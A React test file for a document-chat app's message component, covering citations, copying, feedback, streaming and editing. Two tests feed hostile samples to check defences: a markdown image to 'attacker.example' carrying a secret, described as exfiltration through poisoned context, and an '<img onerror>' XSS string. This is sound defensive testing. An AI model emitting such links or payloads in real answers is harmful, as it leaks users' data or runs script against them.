import { fireEvent, render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import ChatMessage, { type ChatTurn } from '../../src/components/ChatMessage';
import { loadMarkdown } from '../../src/components/markdownLoader';

// The renderer is a lazy chunk the app fetches after boot; loaded first, answers render
// as markdown on their first render, as they do in the app once it has arrived.
beforeAll(async () => {
  await loadMarkdown();
});

function makeTurn(overrides: Partial<ChatTurn>): ChatTurn {
  return {
    id: 'turn-1',
    role: 'user',
    content: 'Hello',
    sources: [],
    timestamp: 0,
    timings: null,
    traceId: null,
    ...overrides,
  };
}

describe('ChatMessage', () => {
  it('renders a user turn without citations', () => {
    render(<ChatMessage turn={makeTurn({ role: 'user', content: 'How do I run this?' })} engineerMode={false} />);

    const message = screen.getByTestId('chat-message');
    expect(message).toHaveAttribute('data-role', 'user');
    expect(screen.getByText('How do I run this?')).toBeInTheDocument();
    expect(screen.queryByTestId('citation-card')).not.toBeInTheDocument();
  });

  it('renders assistant citations always visible, with no toggle', () => {
    render(
      <ChatMessage
        turn={makeTurn({
          role: 'assistant',
          content: 'Start Docker Compose [1].',
          sources: [
            {
              source_number: 1,
              filename: 'guide.md',
              page: 1,
              section: 'Setup',
              chunk_id: 'abc123',
              text: 'Start Docker Compose which launches Qdrant, the API, and the UI.',
            },
          ],
        })}
        engineerMode={false}
      />,
    );

    const message = screen.getByTestId('chat-message');
    expect(message).toHaveAttribute('data-role', 'assistant');
    expect(screen.queryByTestId('chat-message-sources-toggle')).not.toBeInTheDocument();
    expect(screen.getByTestId('citation-card')).toBeInTheDocument();
  });

  it('renders no citations row when the assistant turn has no sources', () => {
    render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer.' })} engineerMode={false} />);

    expect(screen.queryByTestId('chat-message-sources')).not.toBeInTheDocument();
  });

  it('renders an error turn distinctly', () => {
    render(<ChatMessage turn={makeTurn({ role: 'error', content: 'API returned HTTP 502.' })} engineerMode={false} />);

    expect(screen.getByTestId('chat-message')).toHaveAttribute('data-role', 'error');
    expect(screen.getByText('API returned HTTP 502.')).toBeInTheDocument();
  });

  it('announces error turns to assistive tech via role="alert"', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'error', content: 'API returned HTTP 502.', timestamp: Date.now() })}
        engineerMode={false}
      />,
    );

    expect(screen.getByRole('alert')).toHaveTextContent('API returned HTTP 502.');
  });

  it('does not re-announce an error saved before this page load', () => {
    render(
      <ChatMessage turn={makeTurn({ role: 'error', content: 'Old failure.', timestamp: 0 })} engineerMode={false} />,
    );

    expect(screen.getByText('Old failure.')).toBeInTheDocument();
    expect(screen.queryByRole('alert')).not.toBeInTheDocument();
  });

  it('opens answer links in a new tab without a referrer', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'See [the docs](https://example.com/docs).' })}
        engineerMode={false}
      />,
    );

    const link = screen.getByRole('link', { name: 'the docs' });
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  });

  it('disables Regenerate and Retry while another question is in flight', () => {
    const { rerender } = render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Answer.' })}
        engineerMode={false}
        regenerateQuestion="Q?"
        onRetry={vi.fn()}
        busy
      />,
    );
    expect(screen.getByTestId('chat-message-regenerate')).toHaveAttribute('aria-disabled', 'true');

    rerender(
      <ChatMessage
        turn={makeTurn({ role: 'error', content: 'Failed.', question: 'Q?' })}
        engineerMode={false}
        onRetry={vi.fn()}
        busy
      />,
    );
    expect(screen.getByTestId('chat-message-retry')).toHaveAttribute('aria-disabled', 'true');
  });

  it('renders no per-turn trace drawer — trace detail lives in the inspector now', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Answer.', traceId: 'trace-1' })}
        engineerMode={false}
      />,
    );

    expect(screen.queryByTestId('trace-drawer-toggle')).not.toBeInTheDocument();
  });

  it('renders assistant markdown content (bold, lists) as real elements', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: '**Important**\n\n- one\n- two' })}
        engineerMode={false}
      />,
    );

    expect(screen.getByText('Important').tagName).toBe('STRONG');
    expect(screen.getByText('one').closest('ul')).toBeInTheDocument();
    expect(screen.getByText('two').closest('li')).toBeInTheDocument();
  });

  it('never loads a markdown image from an answer (exfiltration via poisoned context)', () => {
    const { container } = render(
      <ChatMessage
        turn={makeTurn({
          role: 'assistant',
          content: 'See chart ![quarterly chart](https://attacker.example/x.png?q=secret) [1].',
        })}
        engineerMode={false}
      />,
    );

    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByText('[quarterly chart]')).toBeInTheDocument();
  });

  it('does not inject raw HTML from assistant content', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: '<img src=x onerror=alert(1)>' })}
        engineerMode={false}
      />,
    );

    expect(document.querySelector('img')).not.toBeInTheDocument();
  });

  it('renders a timestamp for every assistant turn', () => {
    render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer.', timestamp: Date.now() })} engineerMode={false} />);

    expect(document.querySelector('time')).toBeInTheDocument();
  });

  describe('streaming', () => {
    it('renders the streaming skeleton instead of content while content is empty and streamStage is set', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: '' })}
          engineerMode={false}
          streamStage="generating answer…"
        />,
      );

      expect(screen.getByTestId('streaming-skeleton')).toHaveTextContent('generating answer…');
    });

    it('renders real content instead of the skeleton once content has started flowing', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Partial answer' })}
          engineerMode={false}
          streamStage="generating answer…"
        />,
      );

      expect(screen.queryByTestId('streaming-skeleton')).not.toBeInTheDocument();
      expect(screen.getByText('Partial answer')).toBeInTheDocument();
    });
  });

  describe('engineer meta line', () => {
    it('shows duration and model only in engineer mode with timings present', () => {
      render(
        <ChatMessage
          turn={makeTurn({
            role: 'assistant',
            content: 'Answer.',
            timings: { embed_ms: 1, search_ms: 1, rerank_ms: 1, generate_ms: 1, total_ms: 2310, condense_ms: 0 },
          })}
          engineerMode
          currentModelLabel="llama3.1:8b"
        />,
      );

      expect(screen.getByText('2.31s')).toBeInTheDocument();
      expect(screen.getByText('llama3.1:8b')).toBeInTheDocument();
    });

    it('hides the meta line in reader mode', () => {
      render(
        <ChatMessage
          turn={makeTurn({
            role: 'assistant',
            content: 'Answer.',
            timings: { embed_ms: 1, search_ms: 1, rerank_ms: 1, generate_ms: 1, total_ms: 2310, condense_ms: 0 },
          })}
          engineerMode={false}
          currentModelLabel="llama3.1:8b"
        />,
      );

      expect(screen.queryByText('2.31s')).not.toBeInTheDocument();
    });

    it('hides the meta line before timings arrive, even in engineer mode', () => {
      render(
        <ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer.' })} engineerMode currentModelLabel="llama3.1:8b" />,
      );

      expect(screen.queryByText('llama3.1:8b')).not.toBeInTheDocument();
    });
  });

  describe('copy button', () => {
    afterEach(() => {
      vi.unstubAllGlobals();
    });

    it('copies the assistant answer to the clipboard when clicked', async () => {
      const writeText = vi.fn().mockResolvedValue(undefined);
      vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });

      render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer text.' })} engineerMode={false} />);
      await userEvent.click(screen.getByTestId('chat-message-copy'));

      expect(writeText).toHaveBeenCalledWith('Answer text.');
      expect(await screen.findByText('Copied')).toBeInTheDocument();
    });

    it('copies the sources as footnotes, so the [n] markers still resolve', async () => {
      const writeText = vi.fn().mockResolvedValue(undefined);
      vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
      const source = { source_number: 1, filename: 'a.pdf', page: 3, section: 'Terms', chunk_id: 'c', text: 't' };

      render(
        <ChatMessage turn={makeTurn({ role: 'assistant', content: 'Capped [1].', sources: [source] })} engineerMode={false} />,
      );
      await userEvent.click(screen.getByTestId('chat-message-copy'));

      expect(writeText).toHaveBeenCalledWith('Capped [1].\n\n[1] a.pdf · p.3 · Terms');
    });

    it('still copies via execCommand when the clipboard API is unavailable', async () => {
      // Plain HTTP on a LAN address has no navigator.clipboard, and that is a
      // first-class DocRAG deployment — hiding the button there removed the feature
      // from exactly the self-hosting users the project targets.
      vi.stubGlobal('navigator', { ...navigator, clipboard: undefined });
      const execCommand = vi.fn().mockReturnValue(true);
      vi.stubGlobal('document', Object.assign(document, { execCommand }));

      render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer text.' })} engineerMode={false} />);
      await userEvent.click(screen.getByTestId('chat-message-copy'));

      expect(execCommand).toHaveBeenCalledWith('copy');
      expect(await screen.findByText('Copied')).toBeInTheDocument();
      // The temporary textarea must not survive the copy.
      expect(document.querySelectorAll('textarea')).toHaveLength(0);
      // And focus goes back to the button, not to <body>.
      expect(screen.getByTestId('chat-message-copy')).toHaveFocus();
    });

    it('falls back to execCommand when a clipboard write is denied', async () => {
      const writeText = vi.fn().mockRejectedValue(new Error('denied by permissions policy'));
      vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } });
      const execCommand = vi.fn().mockReturnValue(true);
      vi.stubGlobal('document', Object.assign(document, { execCommand }));

      render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer text.' })} engineerMode={false} />);
      await userEvent.click(screen.getByTestId('chat-message-copy'));

      expect(await screen.findByText('Copied')).toBeInTheDocument();
    });

    it('reports failure when both copy paths fail', async () => {
      vi.stubGlobal('navigator', { ...navigator, clipboard: undefined });
      vi.stubGlobal('document', Object.assign(document, { execCommand: vi.fn().mockReturnValue(false) }));

      render(<ChatMessage turn={makeTurn({ role: 'assistant', content: 'Answer text.' })} engineerMode={false} />);
      await userEvent.click(screen.getByTestId('chat-message-copy'));

      expect(await screen.findByText('Copy failed')).toBeInTheDocument();
    });
  });

  it('renders a Retry button on an error turn with a retained question and fires onRetry', async () => {
    const onRetry = vi.fn();
    render(
      <ChatMessage
        turn={makeTurn({ role: 'error', content: 'boom', question: 'What is DocRAG?' })}
        engineerMode={false}
        onRetry={onRetry}
      />,
    );

    await userEvent.click(screen.getByTestId('chat-message-retry'));

    expect(onRetry).toHaveBeenCalledWith('What is DocRAG?');
  });

  it('retries a failed summary as the same summary, and offers no edit for one', async () => {
    const onRetry = vi.fn();
    const task = { mode: 'summarize' as const, filenames: ['a.pdf'] };
    const { unmount } = render(
      <ChatMessage
        turn={makeTurn({ role: 'error', content: 'boom', question: 'Summarize a.pdf', task })}
        engineerMode={false}
        onRetry={onRetry}
      />,
    );

    await userEvent.click(screen.getByTestId('chat-message-retry'));
    expect(onRetry).toHaveBeenCalledWith('Summarize a.pdf', task);
    unmount();

    render(
      <ChatMessage
        turn={makeTurn({ role: 'user', content: 'Summarize a.pdf', task })}
        engineerMode={false}
        onEditQuestion={vi.fn()}
      />,
    );
    expect(screen.queryByRole('button', { name: /edit/i })).not.toBeInTheDocument();
  });

  it('regenerates a summary as a summary and says when it read only part of the document', async () => {
    const onRegenerate = vi.fn();
    const task = { mode: 'compare' as const, filenames: ['a.pdf', 'b.pdf'] };
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'They differ [1].', coverage: { read: 40, total: 300 } })}
        engineerMode={false}
        regenerateQuestion="Compare a.pdf and b.pdf"
        regenerateTask={task}
        onRetry={vi.fn()}
        onRegenerate={onRegenerate}
      />,
    );

    expect(screen.getByTestId('chat-message-coverage')).toHaveTextContent('read 40 of 300 passages');
    await userEvent.click(screen.getByTestId('chat-message-regenerate'));
    // The answer it replaces goes along: kept as an earlier version of the new one.
    expect(onRegenerate).toHaveBeenCalledWith(
      'Compare a.pdf and b.pdf',
      task,
      undefined,
      expect.any(String),
    );
  });

  it('offers suggested follow-ups as one-click questions, held while another is answered', async () => {
    const onAskFollowup = vi.fn();
    const turn = makeTurn({
      role: 'assistant',
      content: 'Alpha [1].',
      followups: ['What about beta?', 'Where is gamma?'],
    });
    const { rerender } = render(
      <ChatMessage turn={turn} engineerMode={false} onAskFollowup={onAskFollowup} />,
    );

    const chips = screen.getAllByTestId('chat-message-followup');
    expect(chips.map((chip) => chip.textContent)).toEqual(['What about beta?', 'Where is gamma?']);
    await userEvent.click(chips[1]);
    expect(onAskFollowup).toHaveBeenCalledWith('Where is gamma?');

    rerender(<ChatMessage turn={turn} engineerMode={false} onAskFollowup={onAskFollowup} busy />);
    expect(screen.getAllByTestId('chat-message-followup')[0]).toHaveAttribute('aria-disabled', 'true');
    // Without the handler (an older answer), nothing is offered.
    rerender(<ChatMessage turn={turn} engineerMode={false} />);
    expect(screen.queryByTestId('chat-message-followup')).not.toBeInTheDocument();
  });

  it('renders no Retry button when the error turn has no retained question', () => {
    render(<ChatMessage turn={makeTurn({ role: 'error', content: 'boom' })} engineerMode={false} onRetry={vi.fn()} />);

    expect(screen.queryByTestId('chat-message-retry')).not.toBeInTheDocument();
  });

  it('renders a Regenerate button on a successful answer and re-asks its question', async () => {
    const onRetry = vi.fn();
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'The answer is 42.' })}
        engineerMode={false}
        onRetry={onRetry}
        regenerateQuestion="What is the answer?"
      />,
    );

    await userEvent.click(screen.getByTestId('chat-message-regenerate'));

    expect(onRetry).toHaveBeenCalledWith('What is the answer?');
  });

  it('renders no Regenerate button without a regenerateQuestion', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'The answer is 42.' })}
        engineerMode={false}
        onRetry={vi.fn()}
      />,
    );

    expect(screen.queryByTestId('chat-message-regenerate')).not.toBeInTheDocument();
  });

  it('renders no Regenerate button on the turn actively streaming', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Partial' })}
        engineerMode={false}
        onRetry={vi.fn()}
        regenerateQuestion="What is the answer?"
        streamStage="generating answer…"
      />,
    );

    expect(screen.queryByTestId('chat-message-regenerate')).not.toBeInTheDocument();
  });

  it('renders a streaming answer block by block with the same markdown as a finished one', () => {
    const content = 'First **bold** point.\n\n- one\n- two\n\nStill going';
    const { rerender } = render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content })}
        engineerMode={false}
        streamStage="generating answer…"
      />,
    );

    expect(screen.getByText('bold').tagName).toBe('STRONG');
    expect(screen.getAllByRole('listitem')).toHaveLength(2);
    expect(screen.getByText('Still going')).toBeInTheDocument();

    rerender(<ChatMessage turn={makeTurn({ role: 'assistant', content })} engineerMode={false} />);
    expect(screen.getByText('bold').tagName).toBe('STRONG');
    // The answer's own list (Reader mode adds "Why this answer?" under it).
    const answer = document.querySelector('.chat-message__markdown') as HTMLElement;
    expect(within(answer).getAllByRole('listitem')).toHaveLength(2);
  });

  it('turns [n] markers into buttons that open and preview the cited source', async () => {
    const onOpenSource = vi.fn();
    const onCitationHover = vi.fn();
    const source = {
      source_number: 2,
      filename: 'guide.pdf',
      page: 4,
      section: 'Setup',
      chunk_id: 'c-2',
      text: 'passage',
    };
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Use docker [2]. Not `arr[2]`. Unknown [7].', sources: [source] })}
        engineerMode={false}
        onOpenSource={onOpenSource}
        onCitationHover={onCitationHover}
      />,
    );

    const chip = screen.getByRole('button', { name: 'Source 2: guide.pdf, page 4' });
    await userEvent.hover(chip);
    expect(onCitationHover).toHaveBeenCalledWith(source);
    // Keyboard focus previews it too.
    onCitationHover.mockClear();
    await userEvent.unhover(chip);
    chip.blur();
    chip.focus();
    expect(onCitationHover).toHaveBeenCalledWith(source);
    await userEvent.click(chip);
    expect(onOpenSource).toHaveBeenCalledWith('guide.pdf', 'c-2', undefined, undefined);
    expect(screen.getAllByTestId('inline-citation')).toHaveLength(1);
    expect(screen.getByText('arr[2]')).toBeInTheDocument();
  });

  it('does not re-open an inline preview when focus returns from the viewer, or on a tap', async () => {
    const onCitationHover = vi.fn();
    const source = {
      source_number: 1,
      filename: 'guide.pdf',
      page: 4,
      section: 'Setup',
      chunk_id: 'c-1',
      text: 'passage',
    };
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Use docker [1].', sources: [source] })}
        engineerMode={false}
        onOpenSource={vi.fn()}
        onCitationHover={onCitationHover}
      />,
    );
    const chip = screen.getByTestId('inline-citation');

    fireEvent.click(chip); // opens the viewer, which later hands focus back
    fireEvent.focus(chip);
    expect(onCitationHover).not.toHaveBeenCalled();

    fireEvent.touchStart(chip);
    fireEvent.mouseEnter(chip); // the mouseenter a tap fires
    expect(onCitationHover).not.toHaveBeenCalled();
  });

  it('renders answer headings below the page title, and wide tables in a scroller', () => {
    const content = '# Summary\n\n## Details\n\n| a | b |\n| - | - |\n| 1 | 2 |';
    render(<ChatMessage turn={makeTurn({ role: 'assistant', content })} engineerMode={false} />);

    expect(screen.getByText('Summary').tagName).toBe('H3');
    expect(screen.getByText('Details').tagName).toBe('H4');
    expect(screen.getByRole('table').parentElement).toHaveClass('chat-message__table-scroll');
  });

  it('opens a source with the passages the answer rests on, to mark them', async () => {
    const onOpenSource = vi.fn();
    const source = {
      source_number: 1,
      filename: 'policy.md',
      page: 1,
      section: 'Leave',
      chunk_id: 'c1',
      text: 'passage',
      spans: [{ start: 4, end: 30, quote: 'Twenty days of leave.' }],
    };
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Twenty days [1].', sources: [source] })}
        engineerMode={false}
        onOpenSource={onOpenSource}
      />,
    );

    await userEvent.click(screen.getByTestId('citation-card'));

    expect(onOpenSource).toHaveBeenCalledWith('policy.md', 'c1', ['Twenty days of leave.'], undefined);
  });

  it('renders no Regenerate button on a user or error turn', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'user', content: 'What is the answer?' })}
        engineerMode={false}
        onRetry={vi.fn()}
        regenerateQuestion="unused"
      />,
    );

    expect(screen.queryByTestId('chat-message-regenerate')).not.toBeInTheDocument();
  });

  describe('feedback', () => {
    it('says what kind of answer was rated: a follow-up, or a summary', async () => {
      const onFeedback = vi.fn();
      const { unmount } = render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Then this.', followUp: true })}
          engineerMode={false}
          regenerateQuestion="And then?"
          feedbackEnabled
          onFeedback={onFeedback}
        />,
      );
      await userEvent.click(screen.getByTestId('chat-message-feedback-up'));
      expect(onFeedback).toHaveBeenLastCalledWith(expect.objectContaining({ kind: 'follow_up' }));
      unmount();

      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'A summary.' })}
          engineerMode={false}
          regenerateQuestion="Summarize a.pdf"
          regenerateTask={{ mode: 'summarize', filenames: ['a.pdf'] }}
          feedbackEnabled
          onFeedback={onFeedback}
        />,
      );
      await userEvent.click(screen.getByTestId('chat-message-feedback-down'));
      expect(onFeedback).toHaveBeenLastCalledWith(expect.objectContaining({ kind: 'summary' }));
    });

    it('renders no feedback buttons when feedbackEnabled is not set', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'The answer is 42.', traceId: 't1' })}
          engineerMode={false}
          regenerateQuestion="What is the answer?"
          onFeedback={vi.fn()}
        />,
      );

      expect(screen.queryByTestId('chat-message-feedback-up')).not.toBeInTheDocument();
      expect(screen.queryByTestId('chat-message-feedback-down')).not.toBeInTheDocument();
    });

    it('renders no feedback buttons on an answer stopped part-way', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'The answer', traceId: 't1', stopped: true })}
          engineerMode={false}
          regenerateQuestion="What is the answer?"
          onFeedback={vi.fn()}
          feedbackEnabled
        />,
      );

      expect(screen.queryByTestId('chat-message-feedback-up')).not.toBeInTheDocument();
    });

    it('reports a full payload on a thumbs-up click, then disables both buttons', async () => {
      const onFeedback = vi.fn();
      render(
        <ChatMessage
          turn={makeTurn({
            role: 'assistant',
            content: 'The answer is 42 [1].',
            traceId: 'trace-1',
            sources: [
              { source_number: 1, filename: 'doc.pdf', page: 3, section: 'Intro', chunk_id: 'c1', text: '' },
            ],
          })}
          engineerMode={false}
          regenerateQuestion="What is the answer?"
          feedbackEnabled
          onFeedback={onFeedback}
        />,
      );

      await userEvent.click(screen.getByTestId('chat-message-feedback-up'));

      expect(onFeedback).toHaveBeenCalledWith({
        turnId: 'turn-1',
        rating: 'up',
        question: 'What is the answer?',
        answerExcerpt: 'The answer is 42 [1].',
        citedFilenames: ['doc.pdf'],
        traceId: 'trace-1',
        kind: 'question',
      });
      expect(screen.getByTestId('chat-message-feedback-up')).toHaveAttribute('aria-disabled', 'true');
      expect(screen.getByTestId('chat-message-feedback-down')).toHaveAttribute('aria-disabled', 'true');
      expect(screen.getByTestId('chat-message-feedback-up')).toHaveAttribute('aria-pressed', 'true');
    });

    it('is a one-shot action — a second click on either button does not call onFeedback again', async () => {
      const onFeedback = vi.fn();
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Answer.' })}
          engineerMode={false}
          regenerateQuestion="Q"
          feedbackEnabled
          onFeedback={onFeedback}
        />,
      );

      await userEvent.click(screen.getByTestId('chat-message-feedback-down'));
      await userEvent.click(screen.getByTestId('chat-message-feedback-up'));

      expect(onFeedback).toHaveBeenCalledTimes(1);
      expect(onFeedback).toHaveBeenCalledWith(expect.objectContaining({ rating: 'down' }));
    });

    it('offers the buttons again when a rating that failed to send is taken back', () => {
      const props = {
        engineerMode: false,
        regenerateQuestion: 'Q?',
        feedbackEnabled: true,
        onFeedback: vi.fn(),
      };
      const { rerender } = render(
        <ChatMessage {...props} turn={makeTurn({ role: 'assistant', content: 'A.', feedback: 'up' })} />,
      );
      expect(screen.getByTestId('chat-message-feedback-up')).toHaveAttribute('aria-disabled', 'true');

      rerender(<ChatMessage {...props} turn={makeTurn({ role: 'assistant', content: 'A.' })} />);

      expect(screen.getByTestId('chat-message-feedback-up')).toBeEnabled();
      expect(screen.getByTestId('chat-message-feedback-up')).toHaveAttribute('aria-pressed', 'false');
    });

    it('keeps a rating saved on the turn, so a remount cannot rate the answer again', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Answer.', feedback: 'down' })}
          engineerMode={false}
          regenerateQuestion="Q?"
          feedbackEnabled
          onFeedback={vi.fn()}
        />,
      );

      expect(screen.getByTestId('chat-message-feedback-down')).toHaveAttribute('aria-pressed', 'true');
      expect(screen.getByTestId('chat-message-feedback-up')).toHaveAttribute('aria-disabled', 'true');
    });

    it('renders no feedback buttons on the turn actively streaming', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Partial' })}
          engineerMode={false}
          regenerateQuestion="Q"
          feedbackEnabled
          onFeedback={vi.fn()}
          streamStage="generating answer…"
        />,
      );

      expect(screen.queryByTestId('chat-message-feedback-up')).not.toBeInTheDocument();
    });

    it('renders no feedback buttons without a regenerateQuestion (no traceable question to attach)', () => {
      render(
        <ChatMessage
          turn={makeTurn({ role: 'assistant', content: 'Answer.' })}
          engineerMode={false}
          feedbackEnabled
          onFeedback={vi.fn()}
        />,
      );

      expect(screen.queryByTestId('chat-message-feedback-up')).not.toBeInTheDocument();
    });

    it('deduplicates repeated citations of the same filename in citedFilenames', async () => {
      const onFeedback = vi.fn();
      render(
        <ChatMessage
          turn={makeTurn({
            role: 'assistant',
            content: 'Answer [1][2].',
            sources: [
              { source_number: 1, filename: 'doc.pdf', page: 1, section: 'A', chunk_id: 'c1', text: '' },
              { source_number: 2, filename: 'doc.pdf', page: 2, section: 'B', chunk_id: 'c2', text: '' },
            ],
          })}
          engineerMode={false}
          regenerateQuestion="Q"
          feedbackEnabled
          onFeedback={onFeedback}
        />,
      );

      await userEvent.click(screen.getByTestId('chat-message-feedback-up'));

      expect(onFeedback).toHaveBeenCalledWith(
        expect.objectContaining({ citedFilenames: ['doc.pdf'] }),
      );
    });
  });
});

describe('ChatMessage answer-progress announcement', () => {
  // Progress is announced once, by ChatThread's status line (see ChatThread.test); a
  // region per message left dozens of them in a long conversation. The answer text is
  // never a live region: it changes on every streamed token.
  it('puts no live region on the answer or the message', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Partial ans' })}
        engineerMode={false}
        streamStage="generating…"
      />,
    );

    expect(screen.queryByRole('status')).not.toBeInTheDocument();
    expect(document.querySelector('[aria-live]')).toBeNull();
  });

  it('edits a question and sends it through onEditQuestion', async () => {
    const onEditQuestion = vi.fn();
    render(
      <ChatMessage
        turn={makeTurn({ id: 'q1', role: 'user', content: 'Old question' })}
        engineerMode={false}
        onEditQuestion={onEditQuestion}
      />,
    );

    await userEvent.click(screen.getByTestId('chat-message-edit'));
    const input = screen.getByTestId('chat-message-edit-input');
    await userEvent.clear(input);
    await userEvent.type(input, 'New question{Enter}');

    expect(onEditQuestion).toHaveBeenCalledWith('q1', 'New question');
    expect(screen.getByText('Old question')).toBeInTheDocument();
  });

  it('Escape abandons an edit without sending it', async () => {
    const onEditQuestion = vi.fn();
    render(
      <ChatMessage turn={makeTurn({ role: 'user', content: 'Q' })} engineerMode={false} onEditQuestion={onEditQuestion} />,
    );

    await userEvent.click(screen.getByTestId('chat-message-edit'));
    await userEvent.keyboard('{Escape}');

    expect(screen.queryByTestId('chat-message-edit-input')).not.toBeInTheDocument();
    expect(onEditQuestion).not.toHaveBeenCalled();
    // Back on the button that opened the editor, not lost to <body>.
    expect(screen.getByTestId('chat-message-edit')).toHaveFocus();
  });

  it('regenerates through onRegenerate (which skips the cache) when given', async () => {
    const onRetry = vi.fn();
    const onRegenerate = vi.fn();
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Answer.' })}
        engineerMode={false}
        regenerateQuestion="Q?"
        onRetry={onRetry}
        onRegenerate={onRegenerate}
      />,
    );

    await userEvent.click(screen.getByTestId('chat-message-regenerate'));

    expect(onRegenerate).toHaveBeenCalledWith('Q?', undefined, undefined, expect.any(String));
    expect(onRetry).not.toHaveBeenCalled();
  });

  it('says when an answer was not found in the documents', () => {
    render(
      <ChatMessage turn={makeTurn({ role: 'assistant', content: 'No info.', notFound: true })} engineerMode={false} />,
    );

    expect(screen.getByTestId('chat-message-not-found')).toHaveTextContent('not in your documents');
  });

  it('flags an answer that cites nothing or was cut off', () => {
    render(
      <ChatMessage
        turn={makeTurn({ role: 'assistant', content: 'Alpha and', uncited: true, truncated: true })}
        engineerMode={false}
      />,
    );

    expect(screen.getByTestId('chat-message-uncited')).toHaveTextContent('no sources cited');
    expect(screen.getByTestId('chat-message-truncated')).toHaveTextContent('cut off');
  });

  it('labels stopped and cached answers', () => {
    render(
      <ChatMessage turn={makeTurn({ role: 'assistant', content: 'Part', stopped: true, cached: true })} engineerMode={false} />,
    );

    expect(screen.getByTestId('chat-message-stopped')).toBeInTheDocument();
    expect(screen.getByTestId('chat-message-cached')).toBeInTheDocument();
  });
});


it('keeps focus on an answer button that turns inactive when pressed', async () => {
  const onRetry = vi.fn();
  const turn = makeTurn({ role: 'assistant', content: 'Answer.' });
  const { rerender } = render(
    <ChatMessage turn={turn} engineerMode={false} regenerateQuestion="Q?" onRetry={onRetry} />,
  );
  const button = screen.getByTestId('chat-message-regenerate');
  button.focus();
  await userEvent.keyboard('{Enter}');
  expect(onRetry).toHaveBeenCalledTimes(1);
  // The question is now being asked: the button stays focused, and does nothing.
  rerender(
    <ChatMessage turn={turn} engineerMode={false} regenerateQuestion="Q?" onRetry={onRetry} busy />,
  );
  expect(document.activeElement).toBe(screen.getByTestId('chat-message-regenerate'));
  await userEvent.keyboard('{Enter}');
  expect(onRetry).toHaveBeenCalledTimes(1);
});
